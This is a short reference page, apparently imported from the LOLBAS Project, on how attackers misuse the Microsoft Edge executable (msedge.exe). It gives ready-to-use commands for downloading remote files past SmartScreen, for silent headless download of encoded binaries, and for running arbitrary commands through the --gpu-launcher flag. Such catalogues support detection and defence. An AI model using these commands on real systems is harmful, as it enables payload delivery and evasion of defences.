---
title: "Msedge.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download, execute]
---
# Msedge.exe

Microsoft Edge browser

## How attackers use it
- **Download** (T1105): Edge will launch and download the file. A 'harmless' file extension (e.g. .txt, .zip) should be appended to avoid SmartScreen.
  `msedge.exe {REMOTEURL:.exe.txt}`
- **Download** (T1105): Edge will silently download the file. File extension should be .html and binaries should be encoded.
  `msedge.exe --headless --enable-logging --disable-gpu --dump-dom "{REMOTEURL:.base64.html}" > {PATH:.b64}`
- **Execute** (T1218.015): Edge spawns cmd.exe as a child process of msedge.exe and executes the specified command
  `msedge.exe --disable-gpu-sandbox --gpu-launcher="{CMD} &&"`

## Normal locations
- `c:\Program Files\Microsoft\Edge\Application\msedge.exe`
- `c:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
